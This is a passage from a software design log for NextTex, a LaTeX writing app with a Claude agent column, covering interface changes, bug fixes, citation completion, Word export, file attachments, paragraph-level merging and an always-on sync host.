before turning it on, that nothing is sent and that it is sixteen
megabytes fetched once. Harper is English only, so it rests in a project
spelled in another language, and the note says so there.

The rules that read LaTeX's masked prose wrongly are off, and so are the
ones that are a matter of the writer's style: the serial comma either
way, and long sentences, which academic prose has by choice.

## 75. A quieter pass, and a width for the list

After the model the app is written with moved to Opus 5.5, the writer
asked for a pass over the whole interface. Every pane was rendered at
four widths and a phone in both themes, and every drawer, menu and card
through the fidelity harness, and read against the direction page and
the style guide. Most of it matched. Four proposals were drawn; the
writer took three and turned down the first, a hanging indent for a
wrapped source line, because writers keep a paragraph on one long line
and an indent under each would read as structure that is not there.

A reply in the Claude column carries no name over it. The pen rule says
whose it is, as the column's header does and as the pen does everywhere
else, and in an exchange of short turns the name was a third of the
column's lines. The time a reply was written floats at the end of its
first line, laid out at rest and shown under the pointer or with focus,
so the prose never moves when it appears; on a touch screen it shows.
The name is still there for a screen reader.

Two notes wait for their moment. The Files drawer's "Drop files here to
add them to the project." no longer sits at its foot for good: while
files from outside the window are dragged over it, the tree lights in the
hint's wash with its edge in the hint, since there the edge says where
the files will land, and the sentence says the tree or a folder will take
them. A drop target is the hint's wash throughout, where it was the
pen's; the pen means the agent. The Claude column's foot says nothing
about cost until the first turn, rather than "0 turns, $0.00".

A project row shows two things under the pointer, Share and More, where
it showed six. Open went, since a press anywhere on the row opens the
project and the screen guide says so; More holds *Download as a zip*,
*Download the PDF*, *Archive* and, last after a rule, *Move to the
trash*. A project whose folder is missing is offered only the last two,
since there is nothing to download. A PDF being typeset says so in the
row. The archived and trash views keep their rows as they were.

Raised by the writer while this was built: on a full-screen ultrawide
window the rows ran the whole width, the name at one end and its time
two thousand pixels away at the other. The head and the rows keep to one
centred column of at most 1040 px (`--nx-list-width`), so New project
stays over the rows it adds to; the app bar is the frame and stays full
width, and the list still scrolls at the window's edge. Below 1120 px
nothing changes.

Two fixes the pass turned up: the model menu offered Opus 5, and offers
Opus 5.5 as the most careful now, with a saved Opus 5 choice carried to
it so the menu still shows the writer's row chosen; and on a phone the
settings pane's heading no longer shares a line with its note, which
drops under it.

## 76. The fix run: what the probe's fixes change on screen

The probe of September 2026 recorded 72 faults, and the run that fixes
them changes little a writer sees. What it does change is drawn on the
direction page under "The fix run's small changes", as the preview of
what is built, since the writer handed the run's design over; this
section says what was built, step by step.

A search with the pattern switch on stops after two seconds of matching
and says so under the field, in the error ink, where a malformed pattern
already says it is not one: "That pattern took too long, so the search
stopped." A pattern with a repeat inside a repeat could run for minutes
on one line and stopped the whole install while it did.

A build scoped to the chapter being edited keeps the errors of the
chapters it did not open, so the gutter, the Build drawer and the strip
go on showing an error in chapter one while the writer types in chapter
two. The strip used to say the build was clean.

Accepting a label, a citation key or a file name from the completion
list inside braces closes the brace when it is open and puts the caret
after it; a brace already there is stepped over. The probe's writer typed
`\ref{`, took a label and typed on, and everything after went into the
argument, a fatal error that until this run also cost the preview its
pages.

When a build stops on a fatal error, the most ordinary being a brace left
open that runs into the end of the file, the preview keeps the last page
that built. One line over it, on the second surface like the find strip,
says so and where the build stopped, with a red dot and *Show the error*,
which opens the Build drawer. If no build has ever made a page, the pane
says "The build stopped before a page was made." with the same button,
where it used to say the document was empty.

Two people who each make a new file of one name while apart keep two
files. The notices region says once, on each machine, "Two people made
chapters/03.tex while apart. One of them is now chapters/03 (2).tex;
nothing was merged." It used to merge the two into one file holding both,
and say nothing.

A comment whose paragraph another editor or a pull replaced is shown as
detached, in the drawer and in the editor, with its quote, the way one
whose text was deleted is. It used to stay underlined on the two letters
the old and new paragraphs happened to share.

A build with more than 500 diagnostics lists every error and the first
warnings up to 500, and the Build drawer ends its list with "And 71,541
more warnings, not listed here. The raw log has every one." The strip
counts them all. A draft with thousands of undefined references used to
send every one to every tab and stop the server while it did.

A letter typed with AltGr is text, never one of the app's chords. On
Windows AltGr reaches the browser as Ctrl and Alt held together, so the
Polish ą, ę and ó, and the euro sign on German and French layouts, were
taken for the chords that show the Claude column, Writing mode and quick
open. A press with AltGraph held, or with Ctrl and Alt making a character
other than the chord's own letter, is left to the text; on a Mac the
chords hold Cmd and are unchanged.

The projects screen draws sooner: the editor, the Claude column and the
file tree are fetched when a project opens, not with the first screen.
The composer's menu opens at its first press, where it used to wait
nearly a second, and a word typed at once after the search chord goes
into the Search drawer's box, never into the document.

The Claude column stays at the bottom while the reader is there when
anything above grows, so opening a folded run of tool calls while a
permission card waits keeps the card's answers in view; its last row used
to slide behind the composer.

An update that does not start comes back by itself. After three starts
that never settle NextTex returns to the version it left, and the update
sheet opens its card with one line in the warning ink, "The update to
3.19.0 did not start.", and under it "NextTex went back to 3.18.8, the
version it was running before. Nothing you wrote is affected." The bar's
update control asks for attention until an update next starts and settles. An
update still being tested says so in the same card as the interface
still being built: "That version is still being tested." or "That
version failed its tests." While an update runs, the step under the
sheet's heading reads "Updating the files" while git applies them.

A second tab signing in to Claude is told, in the sheet's own error line,
"Another tab is signing in to Claude. Finish there, or start again here,
which stops that one.", with *Start again here* under it; the first tab
then says "Another tab started the sign-in again, so this one stopped."

Reading a long document through no longer grows the tab: pages far
behind or ahead of the view let go of their pixels and are drawn again as
they come back, a moment before they are on screen. The first find in a
long PDF reads every page at once and answers sooner.

The Git drawer says what state a terminal left the repository in. While
a merge is in progress it draws a block under the status row: "A merge
is in progress. Two files still have conflicts: main.tex and
references.bib. Finish the merge in a terminal; committing here waits
until it is done." The commit box is not offered until the merge is
finished; it used to commit the conflict markers. A detached head reads
"detached at" and the short commit where the branch goes, where it read
"HEAD (no branch)".

A package install that waits on another project's says so: its button
reads "Waiting to install siunitx", dimmed, and a line under it in the
third ink says "Another project on this computer is installing a
package. This one starts when that finishes."

A replace across the project that could not save a file says so in a
notice: "Replaced 8 matches in 2 files. chapter-2.tex was left as it
was: it was renamed a moment before." In History the replace is one row,
"Replaced \cite with \citep in 3 files", with its files under it. An
upload whose folder went to the trash partway says "2 of 3 files arrived
in figures. spectrum.pdf did not, because the folder was moved to the
trash during the upload." A tab on Windows names a file with forward
slashes, `chapters/one.tex`, as it does everywhere else.

With ChatGPT or a local model, a turn that uses all twelve rounds of
tools ends with a notice in the third ink: "Stopped after 12 rounds of
tools without finishing. Say "carry on" to continue, or ask for less at
once." It used to end as if it had finished. A connection that drops
mid-answer says "The connection to OpenAI dropped partway through the
answer. Try again in a moment." in the error ink, where it showed
Python's own exception. The last permission position's description adds
"With ChatGPT or a local model, a write outside this project is still
refused.", since the providers differ there.

At most three scripts run at once. A fourth is not started, and its
strip says "Not run: 3 are running" while the pane keeps the last run's
output. A figure script whose `scripts/plotstyle.mplstyle` is gone runs
with matplotlib's own style, and the first line of its stderr says so.
A script tab that was running when the connection dropped shows the
truth when it comes back.

A divider between the panes can be moved from the keyboard. Tab reaches
it, and while it has focus it shows the hint line it shows while
dragged. The arrow keys move it 16 px, or 64 with Shift, and Enter puts
it back. At rest it is invisible, as before. A screen reader hears a
build end and an update wanting attention. A thread's card takes focus
when it opens and gives it back when it closes, and the Comments
drawer's Resolve and Delete can be reached without a pointer.

## 77. The fix run's looks and comfort features

Drawn on the direction page under "The fix run: the looks and the comfort
features" and built as drawn, with the differences said there.

The projects screen's way back names its project, "Back to Thesis", with
a chevron. A project row's More menu is the two downloads, Duplicate, a
rule, Archive and Move to the trash; Duplicate copies the folder as
"Thesis copy" and opens it. The New project and Join sheets' Where is one
field with Browse inside it at its end. The composer's menu draws every
choice with a ring and the chosen one filled in the hint, and "Never ask
about anything" in the warning ink. A file's menu ends New file here, New
folder here, Upload here, then after a rule Delete version history and
Move to trash, both in the error ink. The upload sheet says "Into
figures" under its title when a drop chose the folder.

On a narrow source pane the strip drops the caret's line and column
before the word count, and the palette's "Word count" answers in a notice,
"4,210 words in the document, 1,204 of them in main.tex." Text after
`\end{document}` is drawn in the third ink whatever its syntax colour,
and a line under `\end{document}`, in the interface face and the third
ink, says "TeX ignores everything below \end{document}. Move these lines
above it to have them typeset." It was drawn as a hover card and built as
one first; the card opened beside the reference and formula cards over
the same text, and half strength measured under 4.5:1, so the full check
sent it back.

After a rename or a move in the Files drawer, a block under the row asks
"1 file names chapters/one.tex. Change it to chapters/intro.tex?" with
Change it and Leave it, in the tree's own confirmation style with its
warning rule. The comment card has a quiet "Suggest a change" that opens a
second box holding the quoted words; the thread's card shows the old
words struck through in the third ink and the new on the hint's wash, and
Accept stands where Resolve would. The drawer's row says "Suggested", and
once taken "Accepted by you". A commit in the Git drawer shows "Changes
as PDF" under the pointer when latexdiff is here, and the result opens in
a browser tab of its own.

## 78. The agent answers comments

A co-author's comments sat beside the text where only the writer could
answer them, and the agent, which could read and edit every file, could
not see a thread. Drawn on the direction page, "The backlog close-out",
section 1, on 26 September 2026, delegated, and built as drawn.

The agent has two tools, the same in both providers: `list_comments`
reads a file's open threads, or the project's, with each thread's id,
line, quoted words and every message with who wrote it; and
`reply_to_comment` puts one message at the end of one thread. In the
chat the two fold like any tool calls, and a turn that reads and answers
one thread reads "Read the comments on results.tex, replied to a comment
on hexane", the second object found in the threads the drawer already
holds. The reply is a message in the thread like anyone's, under
"Claude", or "ChatGPT" for the OpenAI provider, and that name is drawn in
the pen's ink, the colour the chat gives the agent, rather than a
collaborator's colour. A reply resolves nothing and accepts nothing: the
thread stays open, with Resolve or Accept where they were, for a person
to close. It writes inside the project, as an edit does, so it asks
nothing at the default position.

Rendered for the page, the Comments drawer's row broke its meta word by
word once a thread had a reply count, "1 / reply", "04:11 / AM", since
the row's hover actions keep their width unseen; the short facts no
longer wrap. The drawing had shown the quoted words at the head of the
thread card, which the built card has never carried, and was redrawn to
match it.

## 79. Figures in a Word download

A paper downloaded as Word came out with no figures. pandoc reads
`\includegraphics{plot}` as written, so a figure named without its
suffix, or found through `\graphicspath`, was not found at all, and a
PDF figure, which is what the figure tool makes by default, went into
the `.docx` as a PDF that no Word draws. An SVG went in with no picture
behind it, which only Word 365 shows. Asked for on 26 September 2026,
with the design left to me; drawn on the direction page, "Citations
after a comma, and figures in Word", as the preview of what was built.

Now every figure is found the way TeX finds it, and anything Word
cannot show becomes a 300 dpi picture first: PDF and EPS through
poppler, SVG through resvg, which the installer adds. HTML takes a PDF
figure as SVG, which a browser draws at any size. A picture is the
floor every reader can open, in any Word, LibreOffice or Google Docs;
keeping a vector copy for Word 365 alongside it was weighed and left,
because Word can draw a converted SVG wrongly and nothing here can check
it against Word.

The download never fails over a figure. One that cannot become a
picture shows in the document as its name in brackets, and the corner
says which, in the notice the app already uses: "main.docx is saved. 1
figure could not be made into a picture and shows as its name:
figures/c.eps (no EPS converter on this machine)." An SVG left as SVG
is said too, with what to install. When every figure arrives, nothing
is said.

`tests/test_export.py` covers the two passes' argv, `\graphicspath`
behind a comment, the order a figure is looked for in, a figure outside
the project by `..`, an absolute path and a symlink, each converter
through stand-in tools, the resolution a PNG is stamped with, the tree
rewritten with a lost figure as its name, and the sentences; and with
the real pandoc and poppler, a paper with a PDF found through
`\graphicspath`, a PNG named without its suffix and an SVG, finding a
PNG in the `.docx` for each and no PDF. `tests/api/test_download.py`
checks that only the document's own `.bib` reaches citeproc, the header
naming a missing figure, and that a figure outside the project is never
read. `e2e/specs/export.spec.ts` downloads a `.docx` whose document
names a figure that is not there and finds the sentence in the corner.

## 80. Citations after a comma

`\cite{` offered the project's keys, and the list was right for the
first one only. After `\cite{knuth1984,` it treated the whole argument
as one key, matched nothing and stayed shut, so the second citation was
typed from memory. It matched the key alone, and a writer remembers a
paper by who wrote it, when, or a word of its title more often than by
the key they gave it. And it offered every `.bib` on disk, where a
project with a bibliography per document wants the one in front. Asked
for on 26 September 2026, with the design left to me; drawn on the
direction page, "Citations after a comma, and figures in Word", as the
preview of what was built.

Now the list opens again after each comma, and after a comma and a
space, for the key being typed; the keys already in the braces are not
offered again. It matches the key, any author's surname, the year and
the start of any word of the title, with accents ignored, so "muller"
finds Müller. A key that starts with what was typed comes first, then
one that contains it, then a surname, a year and a title word, and last
a key with the typed letters in order and gaps between. The popup is
the one it was: the kind column's `@`, the key, and the detail column
at the right, now naming every author up to three, "Lambert, Okafor
2020". What matched is marked the way a key's letters always were, in
`--hint` at 600, or in ink on the selected row; a title match adds the
title to the detail column beside the first author, "Knuth 1984, The
TeXbook", with the word marked there; a long title is shown from the
matched word and cut with an ellipsis, so the word is always in the
popup's width. Taking a key in the middle of a list puts the key in and
nothing else, and at the end of an open argument closes the brace as
before. `\cite[see][12]{`, biblatex's prenote and postnote, completes
like a bare `\cite{`; with two optional arguments it offered nothing.

The list is the bibliography the document reads, through its inputs,
found in the map of which documents read which files that the preview
strip already keeps. A document that reads none, or a file no document
on the strip reads, gets every entry in the project, as before, since an
empty list is worse than a long one.

`frontend/src/panes/cite-match.test.ts` covers the document a file
belongs to, the bibliography offered and its fallback, the key after a
comma and the keys around it, the ranking tier by tier with accents and
a surname the short line cut, and what taking a key puts in the text.
`e2e/specs/cite-completion-comma.spec.ts` types a second citation after
a comma in a real editor, finds the first key absent and an unread
`.bib` absent, a surname and a title word matched and marked, and a key
taken in the middle of a list with no stray brace.


## 81. The composer grows as you type

The box in the Claude column's composer was two lines tall however much
was typed into it, so a long question scrolled inside a slot and could
not be read back before it was sent. The writer asked for it to grow as
they type, up to half the column, and to scroll from there.

The box is now as tall as its text. The whole composer card, with its
chips and its row of tools, stops at half the column's height, and from
there the box keeps that height and scrolls with the app's thin
scrollbar. At rest, and after a question is sent, it is back at its two
lines. The half above stays for the conversation, and the last turn
stays in view as the box grows: the stream follows its own height as
well as its rows' now, so a card waiting for an answer is never pushed
behind the composer. Nothing is added to the card and no control
changes; only its height moves. It is drawn on the direction page under
"The composer grows as you type".

*(Historical note: the rendered agent composer was later retired when the
agent pane became an interactive CLI terminal dockable on the right or bottom.)*

## 82. Documents, code and pictures by drag and drop

The writer asked for Word, Excel, PowerPoint, PDF, Markdown, Python and
picture files in their various formats to be droppable on the file tree,
to join the project, and on the Claude composer, from the tree or
straight from the desktop, to go with a question. The composer took four
kinds of picture and nothing else.

**The tree already took every kind.** Its drop and the upload route
never filtered by type, only refusing the files a build would run; what
was missing was proof, since no test had dropped anything but a PNG.
`e2e/specs/tree-kinds.spec.ts` now drops one of each kind on the tree and
two more on a folder, and finds each as a row and on disk. The tree's
paste took only images; it takes any file now, a copied file under its
own name and a screenshot under the dated one it always had. The rows
gained glyphs: a workbook takes the table the data files have, a Word or
OpenDocument text the page of prose, a TIFF, BMP or HEIC the picture,
and a deck the one new glyph, a landscape slide with a title bar, which
differs from every sheet in the set by its shape.

**The composer takes the same kinds**, by the paper clip, by paste, by a
drop from the desktop, or dragged from the tree. A file from the desktop
goes with the question and is kept in `.nexttex/attachments/`, not in
the project; the tree is where a file is kept. A file or folder dragged
from the tree is pointed to by its project path rather than copied, and
its chip shows that path in the code face. A picture's chip keeps its
thumbnail and any other file shows the tree's glyph for its kind. While
a file or a tree row is over the composer, the card takes the hint's
wash and edge, the drop target the tree shows, and the box says "Drop to
send it with your question". A drop of something that cannot go, an
archive say, is named in a notice; a paste of it is left alone, since a
paste is usually text.

**Every kind reaches the agent in a form it can read.** The Claude CLI
reads text, the four common pictures and PDF; the OpenAI provider reads
text alone. So a PDF, Word, Excel or PowerPoint file gets its text
written beside it, and a picture in another format a PNG where
ImageMagick or an SVG converter is here, and the model is told each
file, its kind and the path to read for it. Where no PNG could be made
it is told so, rather than pointed at a picture it cannot open. The
same text reader serves "What Claude reads", which now takes Word,
PowerPoint and Excel documents as well as PDFs and text. At most ten
files go with a question, six of them pictures; a document may be 32 MB
and a picture or a text file 8.

**Found on the way:** the ask route looked an attachment up by its base
name but passed the string it was given to the model, so a body could
dress a real attachment's name up as a path elsewhere and the model was
told that path. It is told the path rebuilt from the base name now.

`tests/test_extract.py` builds a Word file, a deck, a workbook, a PDF and
a BMP byte by byte and checks what comes out of each.
`tests/api/test_attachments.py` checks each kind by its suffix whatever
the browser called it, the Word file's text kept beside it, the limits,
a project file pointed to with its companion, the path fence for project
paths, the rebuilt attachment path and the sentence the model reads.
`frontend/src/panes/file-kinds.test.ts` holds the composer's list and
the server's together and checks the glyphs. `e2e/specs/agent.spec.ts`
attaches a Word file, a script and a TIFF through the picker, drops a
Markdown file and an archive, drags a tree row onto the composer, and
reads back from the scripted agent what it was told.

## 83. A turn nobody in the app started, shown live

Another Claude session reported on 27 September 2026 that the Claude
column stopped showing replies live. A reply to a message from another
session, or to a notice that one had gone idle, appeared only when the
writer next typed, stamped at the writer's own second and sometimes
split in two, so the writer kept sending "?". Its agent's cross-session
address had also changed, and a message sent to the old one was lost.

Both had one cause each. NextTex read the CLI only inside a turn it had
started, so a turn the CLI began on its own waited in the SDK's buffer,
and the next question drained it and stopped at its result, leaving the
answers after it one question late. And the idle reaper counted only
turns NextTex had started as use, so a CLI whose only traffic for half an
hour was other sessions was shut down mid-exchange and came back under a
new address. Now the CLI is read between turns, a turn it begins is run
like any other and counts as use, and nothing is left waiting in the
buffer.

In the column, such a turn is introduced by one quiet line in the tool
line's shape saying where it came from: "A message from nx-tera-uracil",
"Another session finished what it was doing", "A scheduled prompt", "A
message from outside NextTex". The real CLI says where a turn came from
only when it ends, so while the reply streams the line reads "A message
arrived" and takes its name at the end. The sender's name is a step up in ink, the
time is at the line's end, and the message is folded under it, since it
was written for the agent rather than the writer. The reply below is an
ordinary turn, live as it streams, with the working line and Stop in the
header. A question typed during it waits and goes next, through the
queue the composer already had. The line is recorded as itself, so a
reload shows the same line rather than an empty question. It is drawn
on the direction page under "A turn nobody in the app started".

`tests/test_agent_robustness.py` drives the real agent against a client
with the SDK's one buffer: an injected turn is emitted live with its
origin and its own end; the next question gets its own answer and not
the injected one, which is the reported fault; a question during it is
refused, which is what the composer's queue waits on; the reaper waits;
Stop ends it; a stray result between turns is read and not shown; and
each kind of origin is named for the writer. `tests/test_transcript.py`
and `frontend/src/store.test.ts` cover the record, the replay and the
pending question keeping its bubble. `e2e/specs/agent.spec.ts` has the
scripted agent begin such a turn after an asked one, and checks that
the line appears with nothing typed, that a question typed meanwhile
waits and is answered, that the message opens, and that a reload keeps
the line.

## 84. Rebuild everything starts clean

A writing agent reported on 28 September 2026 that overlapping builds
had damaged the files in `build/` four times in two days: an `.aux` cut
short, an empty bibliography that every later build kept, and an
`si.aux` with 8144 NUL bytes that stopped the document building at all.
The writer was offered Rebuild everything, and did not know whether it
cleared those files or only built again. It only built again, over the
same damaged `.aux`, so deleting the file by hand was the only way past.

Rebuild everything now means what it says. It removes the document's
own build files, its `.aux`, `.bbl`, latexmk's record and the rest,
keeps the PDF so the preview has pages while it runs, and builds the
whole document from nothing. Another document's files in the same build
directory are left alone. Rebuild stays the quick one, over what the
last build left. Nothing on screen changes: the button, its place and
its words are the ones the Build drawer already had, so there was
nothing new to draw on the direction page.

The writer should rarely need it. A build that finds its `.aux` cut off
or full of NUL bytes clears it before the engine reads it, and a build
whose bibliography was made from an incomplete `.aux`, which bibtex
says in so many words, is cleaned and run again once, on its own. The
agent's `compile` tool takes `clean` for the same thing, and says when a
build recovered, so it does not look for the fault in the writer's text.
The agent is told never to run pdflatex or bibtex itself, since a second
engine in the build directory is how such files get damaged.

`e2e/specs/clean-rebuild.spec.ts` presses Rebuild and finds a leftover
file kept, presses Rebuild everything and finds it gone with another
document's file untouched, then fills the `.aux` with NUL bytes and
builds past it with Rebuild everything.

## 85. The way to Archived and Trash is always beside the heading

The writer asked on 28 September 2026 how to see archived and trashed
projects, since the projects screen showed no button for them. The way in
was a quiet line under the list, "2 archived · 1 in the trash", drawn only
when one of the two held something. On an install where nothing had been
put away there was no way in at all, and on a long list the line sat below
the last row, out of sight until the list was scrolled to its end. A way in
that appears only once it is needed is one nobody has learned by then,
which is the reason the find field and the sort are always drawn.

Now two quiet links, Archived and Trash, sit beside the Projects heading
in every state of the list. They are the link "Back to projects" already
was in those two views, in the same place and style, so the heading row
reads the same in all three. They carry no count; each view's own line
says how many it holds, and a view with nothing in it opens to its one
sentence with Back to projects. The line under the list is gone; under the
trash the same line still holds Empty the trash. The writer saw the drawing
on the direction page first, as they asked, and approved it as drawn.

`e2e/specs/projects-states.spec.ts` finds both links on a list with nothing
put away, opens the empty Archived view from one, and finds no line under
the list once a project has been archived and another trashed.

Since 4.46.0 the two links are one switch at the head of the list; see the
section on a project's name, its moved folder, and the three lists.

## 86. The preview fades to the new page, in its own ground

The writer said on 28 September 2026 that the preview flashes after each
build: on a white page the pane went black for a frame before the page
appeared, and with Dark page on it went white. Both came from drawing each
page straight into the canvas on screen. The canvas's context is opaque,
so resizing it cleared it to black, and pdf.js paints in stages into
whatever canvas it is given. A dark page was painted in the paper's own
colours first and darkened afterwards, so for a moment it was white. A
rebuild that added or removed a page was worse: the pages were replaced
with new ones that had nothing drawn on them yet.

Now a page's new picture is drawn out of sight, darkened there when the
page is dark, and faded in over the old one in 140 ms, the motion
language's swap. A page that has nothing on it yet shows the ground it is
about to have, the paper or the dark page's surface, never the other. When
the page count changes, the old pages are held still over the new ones
until the pages in view are drawn, and then fade away. Turning Dark page
on or off fades each page from one to the other the same way. The drawing
is in the direction page's Motion section, with a Replay that shows the
old flash beside the fade.

`e2e/specs/preview-swap.spec.ts` reads what the reader sees at one point
of the first page's margin on every frame through three rebuilds, one with
a new page, on a white page and a dark one. Run against the code before
the change, it caught a frame of black on the white page and two of white
on the dark one.

## 87. Panes slide, and the app moves in one language

The writer found panes opening and closing "a bit aggressive", reading
and writing modes most of all, and asked on 28 September 2026 for sliding
that still feels fast, like the Claude column's slide as an overlay, with
one consistent language across the app written into the style guide. The
design was left to me, drawn in the direction page's Motion section with
demos to replay, and built as drawn.

The language is five durations and one curve, the tokens `--dur-quick`,
`--dur-arrive`, `--dur-swap`, `--dur-move` and `--dur-leave`, and the
style guide's new Motion section gives each its job. A folding pane keeps
its width and slides off its outer edge in 140 ms while its neighbour
takes the space; it comes back in 180 ms. The drawer is clipped by its
column narrowing, since the bar stays. Reading and writing modes move
their panes in one timeline. While the preview's width moves, its pages
follow it frame by frame, where they had kept the old size and jumped at
the end. The Collapsed strip a folded pane leaves arrives with the popup
fade once the pane has gone. A sheet's scrim darkens in with the sheet, a
dismissed notice fades out rather than vanishing, and the tutorial panel
slides 24 px in as it fades. A project that opens with folded panes is
placed as it was left, not slid into, and under reduced motion nothing
slides. Every transition that used one of the token values now names the
token, and `kit-rule.test.ts` fails on one that spells it out.

`e2e/specs/motion.spec.ts` reads the pane's margin on every frame through
a fold and an unfold, checks that reading mode moves the source and the
Claude column in the same frames, and that under reduced motion a fold
has no frame in between.

## 88. Two versions of a paragraph, chosen in place

The writer asked on 29 September 2026 for a better offline merge, having
seen block-level editors treat a paragraph as a unit with an id, and
proposed that two people's changes to one paragraph be kept side by side
for them to choose from rather than stitched together by the CRDT. A
block data model was weighed and set aside: a `.tex` file is edited
outside the app, by git and by other editors, where no block id can
live, the editor binds one flat text per file, and the block editors'
rule that a deletion wins throws away an afternoon's rewrite without a
word. The paragraph became the unit of conflict instead, and the
document stays flat.

The rule, per paragraph, against the text both sides last agreed on:
changed on one side, that side's version; changed the same way on both,
once; new on both at one place, both, since neither replaces anything;
changed differently on both, or changed on one and deleted on the other,
both versions between comment lines that name where each came from, so
the file still compiles and both appear in the PDF until somebody
chooses. It applies to two installs that come back together after
writing apart, to a file changed on disk while it was being typed in,
which had been "the file wins", and to a rejoin whose git merge
conflicts. Live typing between two connected installs stays character
level, since each writer sees the other's caret and the mixing happens
in front of them.

In the editor the comment lines are drawn as a bar, as the direction
page's "Two versions of a paragraph" section shows: a row in the second
ink saying what happened, with Keep both; a row per version in the third
ink, "Version from Alice", with Keep this one; the closing line hidden;
and a 2 px rule in `--line` down the region's left edge, the one edge
here that is information. A click is one change to the buffer, which
the shared document carries to everyone. The words stay plain comments
in the file, so a writer in another editor can choose by deleting lines.
One notice per merge says what happened and where, never one per
paragraph. Before any merge each side's own text is saved as a version.

Only one install writes the merge, since the same repair made twice is
two repairs; the other keeps the file off its disk until the repair
arrives, though its editor may show the mixed paragraph for that moment.
With three installs and no host, they can disagree about which of them
is to write it while their links come back, and the merge then stays
the character-level one. The always-on host, part B of the same run, is
the answer to that: it is there, and it writes it.

## 89. An always-on host, for a lab or a spare machine

In the same conversation the writer asked for a "server mode": an
install that stays on so its peers can always sync to it, keeping every
active project in step without anybody opening it, on a home device, a
cloud server, or a lab node hosting a lab's research writing. Much of it
was there already, since every running install opens its shared projects
at start and never closes them for being idle. What was missing was a
way to be that install without being a writer in every project, a way
in with nobody at the keyboard, a machine that starts it at boot, and a
way for the others to tell it from a person.

A host is an ordinary install with one switch on, in Settings, This
install, as the direction page's "The always-on host, in settings" draws
it: the switch, the pairing code with Copy, a Start at boot row where
the machine does not already start NextTex at boot, the paired installs
with Remove under the pointer, and how many projects it keeps and where.
There are no accounts. A writer pastes the code once under Hosts, Add a
host, and from then on every project they share is kept on that host,
with a "Keep on my host" switch in the People drawer to turn it off for
one project. In the People drawer the host is apart from the people,
under "Always on", with a glyph of its own, its connection and no
presence dot; it is never in the strip of who is here, and it never
types. On the lab node, where the writer also writes, their own row
reads "You" with "host" after it.

Several people on one install was considered and set aside: one password,
one Claude account, one author on every version, and every agent command
run as one user who can read every project. The host is the lab's answer
instead: each researcher runs their own install, and the lab's node keeps
their shared projects in step.

The host is also the answer to section 88's gap: when it is linked, it
writes the paragraph merge, and it names each writer for their own
version rather than itself. It builds nothing for a project nobody has
opened on it; opening one there wakes it into an ordinary project.

One thing could not be drawn from the app in the browser tier: the
"Always on" row needs two installs, and that tier runs one. The Python
tests pair two and check the record the row is drawn from.

## 90. Right-click menus

A right-click menu opens where the thing under the pointer already has
two or more actions of its own and no selectable text or link the
browser's menu serves. It repeats those actions and never holds one found
nowhere else, so nothing is learned only by right-clicking. Shift with a
right-click is always the browser's, on every surface, so its menu is one
modifier away wherever the app took the plain right-click. A
`contextmenu` from the keyboard, Shift-F10 or the Menu key, carries no
pointer, and its menu hangs under the button the same menu opens from by
a click. `atPointer` and `claimsRightClick` in
`frontend/src/place-menu.ts` answer both once for every surface; the
direction page's "Right-click menus" section draws each one.

- **A file tree row** opens its `⋯` menu at the pointer. Not while the
  row is being renamed, whose field keeps the browser's Cut and Paste,
  and not inside the menu itself, which is the row's child and would
  otherwise reopen somewhere else. Only one row menu is ever open.
- **The drawer's empty space**, under the rows or in the heading row
  around its buttons, stands for the project's root, and opens a menu of
  the heading row's four buttons: New file, New folder, Upload files and
  Find a file. From here they act at the root, since that is what was
  right-clicked, rather than at the folder in focus as the buttons do.
- **Every tab** opens its strip's menu, acting on that tab. A tab that is
  not in front names its file in the menu's first line, in the kit's
  `MenuHeader`, so the menu says which file it means (section 5's tab
  menu used to refuse any tab but the front one for want of that line).
- **A projects row** opens what its own buttons do: on the list, the More
  menu; an archived row, Open, Restore and Move to the trash; a trashed
  row, Restore and Delete…, which asks on the row as its button does. The
  row's path field and its buttons keep their own right-click.

- **The typeset page** opens the preview footer's controls at the
  pointer, grouped as the footer groups them: Show this in the source,
  which is the double-click's jump asked at the point right-clicked;
  Previous page and Next page in the one-page mode, where the footer's
  arrows are the way to turn; Zoom in, Zoom out, Fit width and Fit page;
  Scroll and One page at a time; the View menu's Dark page, Two pages side
  by side, Rotate a quarter turn and, when turned, Back upright; Find in
  the preview; and Download PDF. A choice the footer shows as a segmented
  pair is a checked row here, as the View menu draws its switches. The
  footer drops controls as the pane narrows, and the menu never does, so
  it is also the way to them in a narrow pane. Over a text selection the
  right-click stays the browser's, for Copy, and before there is a page
  there is nothing to offer. A figure's preview has no source to jump to
  and leaves that first item out, as its double-click does nothing. The
  Markdown and script previews are other components without this footer,
  and keep the browser's menu.
- **A comment's row in the Comments drawer** opens Resolve, or Reopen once
  resolved, and Delete…, which asks "For everyone?" on the row as the
  row's own Delete does.
- **A deleted file's row in Deleted** opens Restore and Delete…, which
  asks "For good?" on the row.
- **A version's row in History** opens Show this version, or Back to now
  when it is the one on screen, which is what a click on the row does;
  then Compare, where the row offers it, and Name it, or Rename once
  named. A row that stands for several files
  changed in one moment has neither and keeps the browser's menu. Escape
  in the menu closes the menu and leaves the panel open; the panel's own
  Escape now yields to a key a menu inside it has claimed.
- **A Coding Agent card in the agent column header** opens Change or
  configure... and, after a divider, the destructive Close agent item
  whenever two or more agents are running in the project. Closing an
  agent immediately terminates its backend process tree. With a single
  agent open, no right-click menu opens. Cards can be dragged horizontally
  to reorder up to four concurrent agents per project, launched from the
  plus button beside the cards using the same AgentSheet chooser, and
  background agent processes stay alive for up to 24 hours of inactivity.

## 91. A table in a reply is a table

The writer found that the agent often answers with a table and the
Claude column showed it as lines of pipes and dashes. The column's
Markdown, `parseBlocks` in `frontend/src/panes/prose.tsx`, knew
headings, paragraphs, lists, quotes and fenced code, and a pipe table
fell through as a paragraph kept literally. The Markdown preview reads
with the same parser, so a README's tables showed the same way there,
and section 39's sentence that the parser deliberately knows no more
than headings, lists, code and quotes no longer holds for tables.

A table starts at a line with a pipe when the line under it is a
delimiter row, dashes and optional colons parted by pipes, with as many
cells as the header. The count is what keeps a sentence holding a pipe,
or text underlined with dashes, from becoming a table. A table may sit
straight under a sentence with no blank line between, as a model writes
"Here they are:" above one, so a paragraph ends where a table starts.
Its rows run to a blank line or a line with no pipe; a short row is
padded and a long one cut to the header's columns, and an escaped pipe
stays in its cell.

It is drawn by `Table`, in the shape the table hover card gives a LaTeX
table: the cells in `t-ui` with tabular figures, the header at 600 with
one hairline in `--line` under it, no rules between rows, and each
column aligned as the colons say. Code, bold and italic in a cell are
drawn as in a sentence. A table wider than its column scrolls inside its
own box, so in the narrow Claude column a table of five or six columns
keeps its columns and the reply around it keeps the column's width. The
first render showed why that needs a rule of its own: left to the
browser, a table in the narrow column shrank every cell to its longest
